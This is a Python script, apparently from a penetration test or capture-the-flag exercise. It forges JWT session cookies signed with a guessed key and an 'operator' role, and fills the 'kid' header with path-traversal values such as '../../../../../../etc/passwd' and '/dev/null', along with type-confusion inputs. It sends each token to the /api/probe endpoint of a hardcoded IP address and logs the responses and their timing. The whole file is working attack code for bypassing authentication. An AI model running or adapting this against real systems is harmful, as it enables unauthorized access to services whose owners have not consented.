import urllib.request, urllib.error, json, base64, time, hmac, hashlib
BASE="http://20.207.193.56:8796"
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mk(kid, role="operator", key=b"test", alg="HS256", extra=None):
    h={"alg":alg,"typ":"JWT","kid":kid}
    if extra: h.update(extra)
    p={"email":"r72@example.com","role":role,"exp":int(time.time())+3600}
    si=b64(json.dumps(h,separators=(',',':')).encode())+"."+b64(json.dumps(p,separators=(',',':')).encode())
    sig=b64(hmac.new(key, si.encode(), hashlib.sha256).digest())
    return si+"."+sig
kids=["default","operator","admin","nonexistent-xyz","","../nonexistent-xyz","../../nonexistent-xyz","/nonexistent-xyz","../../../../../../nonexistent-xyz",0,1,None,True,"default ","default/","a"*5000,"../"*8+"etc/passwd","../../../../../../etc/passwd","/etc/passwd","../../../../../../dev/null","/dev/null"]
for kid in kids:
    try:
        tok=mk(kid)
    except Exception as e:
        print(kid, "mkerr", e); continue
    req=urllib.request.Request(BASE+"/api/probe", data=b'{"url":"http://example.com/"}', headers={"Content-Type":"application/json","Cookie":"ct_session="+tok})
    t0=time.time()
    try:
        r=urllib.request.urlopen(req, timeout=15); code=r.status; body=r.read(200)
    except urllib.error.HTTPError as e:
        code=e.code; body=e.read(200)
    except Exception as e:
        code="ERR"; body=str(e).encode()
    dt=time.time()-t0
    print(f"kid={str(kid)[:40]!r:45} code={code} dt={dt:.2f} body={body[:120]!r}")
    time.sleep(0.4)
